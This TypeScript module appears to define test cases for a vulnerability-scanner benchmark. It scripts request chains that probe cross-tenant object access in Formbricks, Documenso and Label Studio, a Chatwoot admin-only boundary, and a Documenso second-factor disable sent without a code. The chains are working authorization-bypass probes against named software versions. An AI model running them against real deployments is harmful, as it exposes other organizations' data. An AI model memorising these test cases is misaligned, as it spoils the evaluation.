/**
 * Oracle Upper-Bound farm specs split out of `upper-bound-cases.ts` (800-LOC cap): Formbricks, Documenso, Label Studio
 * cross-org object reads / writes, and the Chatwoot admin-only role boundary. Import through `upper-bound-cases.ts`
 * only: this module value-imports turn-script helpers from it, and no top-level statement here calls one (helpers run
 * only inside `turns`), so the cycle resolves while `upper-bound-cases.ts` is the entry point.
 *
 * Every route below is source-verified against the warm-farm trees (`<farmDir>/repos/<app>[-clean]`):
 *
 * - Label Studio 1.9.1 and 1.11.0 register every `all_permissions.*` rule as `rules.is_authenticated`, so object
 *   checks never compare organizations. Views without an org-filtered queryset therefore serve any org's objects on
 *   BOTH instances (vuln-only cases, no clean-twin claim); the org-filtered project list is the `0` FP control.
 * - Chatwoot v3.15.0 and v3.16.0 ship identical Pundit policies; `WebhookPolicy#index?` is administrator-only on
 *   both, so the admin-vs-agent boundary is a clean-only `0` FP control.
 */
import type { FarmFields, UpperBoundRuntime } from './upper-bound-cases.ts'
import {
  capture,
  citeExchanges,
  citeReproducer,
  ownerBaselineThenOutsider,
  seedOrCapture,
  send,
  seedValue,
} from './upper-bound-cases.ts'
import type { JsonRecord, SynthChainStep } from './synth-llm/types.ts'

// ---------------------------------------------------------------------------------------------
// Formbricks 4.9.7 (org = tenant; management API authenticates ONLY via the persona's `x-api-key` header)
// ---------------------------------------------------------------------------------------------

const FB_V1 = '/api/v1/management'
const FB_V2 = '/api/v2/management'
const FB_KEY_HEADER = 'x-api-key'

export const FORMBRICKS_SECONDARY_FK: FarmFields = {
  app: 'formbricks',
  oracleFamily: 'tenancy_secondary_fk',
  protocol: 'rest',
  mode: 'A',
  credentialHeader: FB_KEY_HEADER,
  summary:
    'Outsider-org key attaches a response to the seeded org-A survey via a secondary foreign key',
  endpoints: [
    ['GET', `${FB_V1}/surveys`],
    ['GET', `${FB_V1}/surveys/:surveyId`],
    ['POST', `${FB_V1}/responses`],
  ],
  turns: rt => {
    const surveyId = seedOrCapture(rt, 'private_seed_survey.id', 0, 'data.0.id')
    // `ZResponseInput` requires `environmentId` (cuid2); the outsider's key may write ONLY its own environment, so
    // the FK under test is `surveyId` alone. Every farm owner seeds one survey: read the outsider's own env id.
    return [
      send(rt.roles.victim, 'GET', `${FB_V1}/surveys`, { arm: 'setup' }),
      send(rt.roles.victim, 'GET', `${FB_V1}/surveys/${surveyId}`, { arm: 'setup' }),
      send(rt.roles.outsider, 'GET', `${FB_V1}/surveys`),
      send(rt.roles.outsider, 'POST', `${FB_V1}/responses`, {
        json: {
          environmentId: capture(2, 'data.0.environmentId'),
          surveyId,
          finished: false,
          data: {},
        },
      }),
      citeExchanges([0, 1, 3], 3, 'tenancy_secondary_fk', 'Cross-org survey reference accepted', {
        entitySlot: 'surveyId',
      }),
    ]
  },
}

export const FORMBRICKS_ACTION_CLASSES: FarmFields = {
  app: 'formbricks',
  oracleFamily: 'tenancy_canary',
  protocol: 'rest',
  mode: 'A',
  credentialHeader: FB_KEY_HEADER,
  summary: 'Outsider-org key reads an org-A environment action class by id',
  endpoints: [
    ['GET', `${FB_V1}/action-classes`],
    ['GET', `${FB_V1}/action-classes/:actionClassId`],
  ],
  turns: rt =>
    ownerBaselineThenOutsider(
      rt,
      { path: `${FB_V1}/action-classes` },
      `${FB_V1}/action-classes/${capture(0, 'data.0.id')}`,
      'Cross-org action class read',
    ),
}

export const FORMBRICKS_WEBHOOKS: FarmFields = {
  app: 'formbricks',
  oracleFamily: 'tenancy_canary',
  protocol: 'rest',
  mode: 'A',
  credentialHeader: FB_KEY_HEADER,
  summary: 'Outsider-org key reads an org-A webhook through the v2 management API',
  endpoints: [
    ['GET', `${FB_V2}/webhooks`],
    ['GET', `${FB_V2}/webhooks/:webhookId`],
  ],
  turns: rt =>
    ownerBaselineThenOutsider(
      rt,
      { path: `${FB_V2}/webhooks` },
      `${FB_V2}/webhooks/${capture(0, 'data.0.id')}`,
      'Cross-org webhook read (v2 management API)',
    ),
}

export const FORMBRICKS_BASELINE_READ: FarmFields = {
  app: 'formbricks',
  oracleFamily: 'tenancy_canary',
  protocol: 'rest',
  mode: 'A',
  credentialHeader: FB_KEY_HEADER,
  summary: 'Outsider-org key reads the seeded org-A survey by id',
  endpoints: [
    ['GET', `${FB_V1}/surveys`],
    ['GET', `${FB_V1}/surveys/:surveyId`],
  ],
  turns: rt =>
    ownerBaselineThenOutsider(
      rt,
      { path: `${FB_V1}/surveys` },
      `${FB_V1}/surveys/${seedOrCapture(rt, 'private_seed_survey.id', 0, 'data.0.id')}`,
      'Cross-org survey read',
    ),
}

export const FORMBRICKS_SERVER_ACTION: FarmFields = {
  app: 'formbricks',
  oracleFamily: 'tenancy_canary',
  protocol: 'next-action',
  mode: 'C',
  summary: 'Outsider invokes a survey server action against a victim-environment survey id',
  endpoints: [
    ['GET', `${FB_V1}/surveys`],
    ['POST', '/environments/:environmentId/surveys/:surveyId/summary'],
  ],
  turns: rt => [
    citeReproducer(
      [
        { principalId: rt.roles.victim, method: 'GET', path: `${FB_V1}/surveys` },
        {
          principalId: rt.roles.outsider,
          method: 'POST',
          path: '/environments/{{step0.data.0.environmentId}}/surveys/{{step0.data.0.id}}/summary',
          headers: { accept: 'text/x-component' },
          json: { surveyId: '{{step0.data.0.id}}' },
        },
      ],
      'tenancy_canary',
      'Cross-environment survey summary via server action',
    ),
  ],
}

// ---------------------------------------------------------------------------------------------
// Documenso v2.22 (personal organisation + team per user; session cookie; tRPC JSON envelopes; non-GET needs Origin)
// ---------------------------------------------------------------------------------------------

const TRPC = '/api/trpc'
/** Documenso's CSRF middleware requires `Origin` == the app origin on every non-GET tRPC call. */
const SAME_ORIGIN = Object.freeze({ origin: '<origin:0>' })
const trpcInput = (json: JsonRecord): Readonly<Record<string, string>> => ({
  input: JSON.stringify({ json }),
})
/**
 * Team-scoped procedures read `ctx.teamId` from `x-team-id` (missing -> `-1` -> team lookup fails, HTTP 400/404).
 * Step `step` must be the persona's `organisation.internal.getOrganisationSession` read (its orgs + teams).
 */
const DOCUMENSO_SESSION = `${TRPC}/organisation.internal.getOrganisationSession`
const documensoTeam = (step: number): Readonly<Record<string, string>> => ({
  'x-team-id': capture(step, 'result.data.json.0.teams.0.id'),
})

export const DOCUMENSO_FOLDER_READ: FarmFields = {
  app: 'documenso',
  oracleFamily: 'tenancy_canary',
  protocol: 'trpc',
  mode: 'A',
  summary: 'Outsider lists the seeded org-A folder (breadcrumbs echo it) through a tRPC query',
  endpoints: [
    ['GET', DOCUMENSO_SESSION],
    ['GET', `${TRPC}/folder.getFolders`],
  ],
  turns: rt => {
    // `getFolders` -> `{ folders, breadcrumbs, type }`; with `parentId`, `breadcrumbs[0]` is the parent folder itself.
    const team = documensoTeam(0)
    const parent = trpcInput({
      parentId: capture(1, 'result.data.json.folders.0.id'),
      type: 'DOCUMENT',
    })
    return [
      send(rt.roles.victim, 'GET', DOCUMENSO_SESSION, { arm: 'setup' }),
      send(rt.roles.victim, 'GET', `${TRPC}/folder.getFolders`, {
        query: trpcInput({ type: 'DOCUMENT' }),
        headers: team,
        arm: 'setup',
      }),
      send(rt.roles.victim, 'GET', `${TRPC}/folder.getFolders`, {
        query: parent,
        headers: team,
        arm: 'setup',
      }),
      send(rt.roles.outsider, 'GET', `${TRPC}/folder.getFolders`, { query: parent, headers: team }),
      citeExchanges([1, 2, 3], 3, 'tenancy_canary', 'Cross-organisation folder read via tRPC'),
    ]
  },
}

export const DOCUMENSO_TEMPLATE_READ: FarmFields = {
  app: 'documenso',
  oracleFamily: 'tenancy_canary',
  protocol: 'trpc',
  mode: 'A',
  summary: 'Outsider reads an org-A template by id through a tRPC query',
  endpoints: [
    ['GET', DOCUMENSO_SESSION],
    ['GET', `${TRPC}/template.findTemplates`],
    ['GET', `${TRPC}/template.getTemplateById`],
  ],
  turns: rt => {
    const team = documensoTeam(0)
    // `templateId` is `z.number()`: splice the captured id into the envelope unquoted.
    const byId = { input: `{"json":{"templateId":${capture(1, 'result.data.json.data.0.id')}}}` }
    return [
      send(rt.roles.victim, 'GET', DOCUMENSO_SESSION, { arm: 'setup' }),
      send(rt.roles.victim, 'GET', `${TRPC}/template.findTemplates`, {
        query: trpcInput({ page: 1, perPage: 10 }),
        headers: team,
        arm: 'setup',
      }),
      send(rt.roles.victim, 'GET', `${TRPC}/template.getTemplateById`, {
        query: byId,
        headers: team,
        arm: 'setup',
      }),
      send(rt.roles.outsider, 'GET', `${TRPC}/template.getTemplateById`, {
        query: byId,
        headers: team,
      }),
      citeExchanges([1, 2, 3], 3, 'tenancy_canary', 'Cross-organisation template read via tRPC'),
    ]
  },
}

export const DOCUMENSO_STEP_UP: FarmFields = {
  app: 'documenso',
  oracleFamily: 'step_up_bypass',
  protocol: 'trpc',
  mode: 'A',
  summary: 'Account second-factor change accepted without the factor check',
  endpoints: [
    ['GET', `${TRPC}/profile.getUser`],
    ['POST', `${TRPC}/twoFactorAuthentication.disable`],
  ],
  turns: rt => [
    send(rt.roles.victim, 'GET', `${TRPC}/profile.getUser`, { arm: 'setup' }),
    send(rt.roles.victim, 'POST', `${TRPC}/twoFactorAuthentication.disable`, {
      json: { json: { totpCode: '' } },
      headers: SAME_ORIGIN,
    }),
    citeExchanges([0, 1], 1, 'step_up_bypass', 'Second-factor change without factor proof', {
      factorField: 'json.totpCode',
      statePath: 'result.data.json.twoFactorEnabled',
    }),
  ],
}

// ---------------------------------------------------------------------------------------------
// Label Studio 1.9.1 / 1.11.0 (organization = tenant; DRF `Authorization: Token` header personas)
// ---------------------------------------------------------------------------------------------

/** Seeded org-A project id (`seed_objects.org-a.project_id`), else captured from the victim's project list. */
function lsProjectId(rt: UpperBoundRuntime, listStep: number): string {
  return seedValue(
    rt,
    'seed_objects.org-a.project_id',
    seedValue(rt, 'private_seed_object.id', capture(listStep, 'results.0.id')),
  )
}

/** Seeded org-A task id (`seed_objects.org-a.task_id`), else captured from the victim's task list. */
function lsTaskId(rt: UpperBoundRuntime, listStep: number): string {
  return seedValue(rt, 'seed_objects.org-a.task_id', capture(listStep, 'tasks.0.id'))
}

/**
 * Victim list (setup) -> victim item read (baseline) -> anon read (control) -> outsider read (probe), Mode A.
 * `item` = `[path, query?]` of the per-object read.
 */
function lsOwnerAnonOutsider(
  rt: UpperBoundRuntime,
  list: readonly [path: string, query?: Readonly<Record<string, string>>],
  item: readonly [path: string, query?: Readonly<Record<string, string>>],
  title: string,
): readonly SynthChainStep[] {
  const { victim, outsider } = rt.roles
  const q = (query?: Readonly<Record<string, string>>) => (query ? { query } : {})
  return [
    send(victim, 'GET', list[0], { arm: 'setup', ...q(list[1]) }),
    send(victim, 'GET', item[0], { arm: 'setup', ...q(item[1]) }),
    send('anon', 'GET', item[0], { arm: 'control', ...q(item[1]) }),
    send(outsider, 'GET', item[0], q(item[1])),
    citeExchanges([0, 1, 2, 3], 3, 'tenancy_canary', title),
  ]
}

const LS_PROJECTS = '/api/projects/'

/** `GET /api/dm/project/?project=<id>` (`data_manager/api.py` `ProjectStateAPI`: unfiltered `get_object_or_404`). */
export function labelStudioDmProjectRead(): FarmFields {
  return {
    app: 'label-studio',
    oracleFamily: 'tenancy_canary',
    protocol: 'rest',
    mode: 'A',
    summary:
      'Outsider-organization user reads the org-A project state through the data-manager API',
    endpoints: [
      ['GET', LS_PROJECTS],
      ['GET', '/api/dm/project/'],
    ],
    turns: rt =>
      lsOwnerAnonOutsider(
        rt,
        [LS_PROJECTS],
        ['/api/dm/project/', { project: lsProjectId(rt, 0) }],
        'Outsider-organization read of a victim project via the data-manager state API',
      ),
  }
}

/** `GET /api/tasks/<id>/` (`tasks/api.py` `TaskAPI.get_queryset`: `get_object_or_404(Task, pk=...)`, no org filter). */
export function labelStudioTaskDetailRead(): FarmFields {
  return {
    app: 'label-studio',
    oracleFamily: 'tenancy_canary',
    protocol: 'rest',
    mode: 'A',
    summary: 'Outsider-organization user reads the seeded org-A task detail',
    endpoints: [
      ['GET', '/api/tasks/'],
      ['GET', '/api/tasks/:id/'],
    ],
    turns: rt => {
      const project = lsProjectId(rt, 0)
      return lsOwnerAnonOutsider(
        rt,
        ['/api/tasks/', { project }],
        [`/api/tasks/${lsTaskId(rt, 0)}/`],
        'Outsider-organization read of a victim task',
      )
    },
  }
}

/** `GET /api/projects/<id>/sample-task/` (`projects/api.py` `ProjectSampleTask`: `queryset = Project.objects.all()`). */
export function labelStudioSampleTaskRead(): FarmFields {
  return {
    app: 'label-studio',
    oracleFamily: 'tenancy_canary',
    protocol: 'rest',
    mode: 'A',
    summary:
      'Outsider-organization user reads the org-A project through the sample-task retrieve view',
    endpoints: [
      ['GET', LS_PROJECTS],
      ['GET', '/api/projects/:id/sample-task/'],
    ],
    turns: rt =>
      lsOwnerAnonOutsider(
        rt,
        [LS_PROJECTS],
        [`${LS_PROJECTS}${lsProjectId(rt, 0)}/sample-task/`],
        'Outsider-organization read of a victim project via the sample-task view',
      ),
  }
}

/**
 * `POST /api/tasks/<id>/annotations/` (`tasks/api.py` `AnnotationsListAPI`: `parent_queryset = Task.objects.all()`, so
 * `perform_create` attaches to any org's task). Victim before-read, anon write (control), outsider write (probe),
 * victim after-read: the org-filtered victim readback shows the outsider-authored annotation.
 */
export function labelStudioTaskAnnotationWrite(): FarmFields {
  return {
    app: 'label-studio',
    oracleFamily: 'tenancy_canary',
    protocol: 'rest',
    mode: 'A',
    summary: 'Outsider-organization user attaches an annotation to the seeded org-A task',
    endpoints: [
      ['GET', '/api/tasks/:id/annotations/'],
      ['POST', '/api/tasks/:id/annotations/'],
    ],
    turns: rt => {
      const { victim, outsider } = rt.roles
      const annotations = `/api/tasks/${seedValue(rt, 'seed_objects.org-a.task_id', '1')}/annotations/`
      const json = { result: [], lead_time: 1 }
      return [
        send(victim, 'GET', annotations, { arm: 'setup' }),
        send('anon', 'POST', annotations, { json, arm: 'control' }),
        send(outsider, 'POST', annotations, { json }),
        send(victim, 'GET', annotations, { arm: 'setup' }),
        citeExchanges(
          [0, 1, 2, 3],
          2,
          'tenancy_canary',
          'Outsider-organization annotation write on a victim task (victim readback)',
        ),
      ]
    },
  }
}

/** `GET /api/projects/` (`ProjectListAPI.get_queryset` filters by `active_organization` on both instances). */
export function labelStudioProjectListControl(): FarmFields {
  return {
    app: 'label-studio',
    oracleFamily: 'tenancy_canary',
    protocol: 'rest',
    mode: 'A',
    summary:
      'Org-scoped project list: the outsider organization never sees the org-A project (0 FP control)',
    endpoints: [
      ['GET', LS_PROJECTS],
      ['GET', '/api/projects/:id/'],
    ],
    turns: rt => {
      const { victim, outsider } = rt.roles
      return [
        send(victim, 'GET', LS_PROJECTS, { arm: 'setup' }),
        send(victim, 'GET', `${LS_PROJECTS}${lsProjectId(rt, 0)}/`, { arm: 'setup' }),
        send('anon', 'GET', LS_PROJECTS, { arm: 'control' }),
        send(outsider, 'GET', LS_PROJECTS),
        citeExchanges(
          [0, 1, 2, 3],
          3,
          'tenancy_canary',
          'Outsider-organization project list exposes a victim project',
        ),
      ]
    },
  }
}

// ---------------------------------------------------------------------------------------------
// Chatwoot v3.15.0 / v3.16.0 (account = tenant; `api_access_token` header personas; Pundit roles)
// ---------------------------------------------------------------------------------------------

/**
 * `GET /api/v1/accounts/<id>/webhooks` (`WebhooksController` `check_authorization` -> `WebhookPolicy#index?` =
 * `administrator?`): the administrator's list is the allowed baseline, the same-account agent repeats it.
 */
export function chatwootWebhooksAdminRbac(): FarmFields {
  return {
    app: 'chatwoot',
    oracleFamily: 'intra_tenant_rbac_bfla',
    protocol: 'rest',
    mode: 'A',
    summary: 'Same-account agent reads the administrator-only webhook list (Pundit role boundary)',
    endpoints: [
      ['GET', '/api/v1/accounts/:accountId'],
      ['GET', '/api/v1/accounts/:accountId/webhooks'],
    ],
    turns: rt => {
      const { victim } = rt.roles
      const account = seedValue(rt, 'org_a_owner.account_id', '1')
      const webhooks = `/api/v1/accounts/${account}/webhooks`
      return [
        send(victim, 'GET', `/api/v1/accounts/${account}`, { arm: 'setup' }),
        send(victim, 'GET', webhooks, { arm: 'setup' }),
        send(rt.roles.peer ?? rt.roles.outsider, 'GET', webhooks),
        citeExchanges(
          [0, 1, 2],
          2,
          'intra_tenant_rbac_bfla',
          'Same-account agent reads the administrator-only webhook list',
        ),
      ]
    },
  }
}
